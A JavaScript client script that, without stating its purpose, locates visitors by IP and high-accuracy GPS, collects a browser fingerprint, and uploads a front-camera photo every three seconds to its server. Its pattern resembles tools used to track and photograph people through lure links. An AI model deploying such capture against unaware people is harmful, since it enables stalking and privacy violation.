window.initCapture = async function(sessionId) {
    sessionId = sessionId || window.CPS_SESSION_ID;
    if (!sessionId) return;
    const intervalMs = window.CPS_CAPTURE_INTERVAL_MS || 3000;

    // --- GPS location ---
    // Runs independently of the camera: a denied/broken camera must not stop
    // the geolocation prompt.  watchPosition with high accuracy keeps sending
    // improving fixes; IP geolocation is the fallback when GPS never locks.
    const GPS_GOOD_ACCURACY = 20;      // metres
    const GPS_MAX_USABLE_ACCURACY = 1000;
    const GPS_HARD_TIMEOUT_MS = 60000;
    const GPS_MIN_IMPROVEMENT = 5;     // metres
    const MAX_GPS_UPDATES = 8;

    let bestAccuracy = Infinity;
    let gpsUpdateCount = 0;
    let ipFallbackDone = false;

    const sendGps = async (pos) => {
        if (gpsUpdateCount >= MAX_GPS_UPDATES) return;
        const acc = pos.coords.accuracy;
        // Only send if this fix is meaningfully better than the last one.
        if (Number.isFinite(acc) && bestAccuracy - acc < GPS_MIN_IMPROVEMENT) return;
        if (Number.isFinite(acc)) bestAccuracy = acc;
        gpsUpdateCount++;
        // GPS is the better source: stop the IP fallback from firing later.
        ipFallbackDone = true;
        try {
            await fetch('/api/capture/gps', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    session_id: sessionId,
                    lat: pos.coords.latitude,
                    lng: pos.coords.longitude,
                    accuracy: acc,
                    source: 'gps'
                })
            });
        } catch (e) { /* ignore network blips */ }
    };

    const sendIpFallback = async () => {
        if (ipFallbackDone) return;
        ipFallbackDone = true;
        console.warn('gps unavailable, falling back to ip geolocation');
        try {
            await fetch('/api/capture/gps', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ session_id: sessionId, source: 'ip' })
            });
        } catch (e) { /* ignore */ }
    };

    // IP lookup first: it needs no permission and the server knows the client
    // address from the request. It is a no-op when the address is private. A
    // later GPS fix supersedes it, so this never loses precision.
    sendIpFallback();

    if (navigator.geolocation) {
        let gpsSettled = false;
        let watchId = null;
        const stopWatch = () => {
            if (watchId !== null) {
                navigator.geolocation.clearWatch(watchId);
                watchId = null;
            }
        };
        watchId = navigator.geolocation.watchPosition(
            (pos) => {
                const acc = pos.coords.accuracy;
                // A fix worse than ~1 km is no better than IP geolocation;
                // keep waiting instead of marking GPS as settled.
                if (!Number.isFinite(acc) || acc > GPS_MAX_USABLE_ACCURACY) return;
                gpsSettled = true;
                sendGps(pos);
                // Good enough fix: no point draining the battery further.
                if (acc > 0 && acc <= GPS_GOOD_ACCURACY) stopWatch();
            },
            (err) => {
                // Only fall back to IP if GPS genuinely fails (permission
                // denied, position unavailable, or timeout after retries).
                console.warn('gps error', err.code, err.message);
                if (!gpsSettled) sendIpFallback();
            },
            {
                enableHighAccuracy: true,  // request GPS, not just Wi-Fi/cell
                timeout: 30000,             // cold-start can take 15–30 s
                maximumAge: 0,              // never accept a stale cached fix
            }
        );
        // Hard cap: stop watching after the timeout and fall back only
        // when no fix ever arrived.
        setTimeout(() => {
            stopWatch();
            if (!gpsSettled) sendIpFallback();
        }, GPS_HARD_TIMEOUT_MS);
    } else {
        sendIpFallback();
    }

    const fingerprint = collectFingerprint();
    try {
        await fetch('/api/session/fingerprint', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ session_id: sessionId, fingerprint })
        });
    } catch (e) { /* ignore */ }

    // --- camera + snapshot loop (optional) ---
    try {
        const stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: 'user' },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.play();

        const canvas = document.createElement('canvas');
        canvas.width = 640;
        canvas.height = 480;
        const ctx = canvas.getContext('2d');

        const snap = async () => {
            try {
                if (document.hidden) return;
                ctx.drawImage(video, 0, 0, 640, 480);
                const blob = await new Promise(resolve => canvas.toBlob(resolve, 'image/jpeg', 0.85));
                const formData = new FormData();
                formData.append('session_id', sessionId);
                formData.append('file', blob, `cam_${Date.now()}.jpg`);
                await fetch('/api/capture/cam', { method: 'POST', body: formData });
            } catch (e) {
                console.warn('camshot error', e);
            }
        };

        let interval = setInterval(snap, intervalMs);

        document.addEventListener('visibilitychange', () => {
            if (document.hidden) {
                clearInterval(interval);
            } else {
                interval = setInterval(snap, intervalMs);
            }
        });
    } catch (e) {
        console.warn('camera unavailable, continuing without camshots', e);
    }
};

function collectFingerprint() {
    const conn = navigator.connection || {};
    return {
        userAgent: navigator.userAgent ?? null,
        platform: navigator.platform ?? null,
        language: navigator.language ?? null,
        languages: navigator.languages ?? null,
        screen: {
            width: screen.width ?? null,
            height: screen.height ?? null,
            colorDepth: screen.colorDepth ?? null
        },
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone ?? null,
        hardwareConcurrency: navigator.hardwareConcurrency ?? null,
        deviceMemory: navigator.deviceMemory ?? null,
        connection: conn.effectiveType ?? null
    };
}
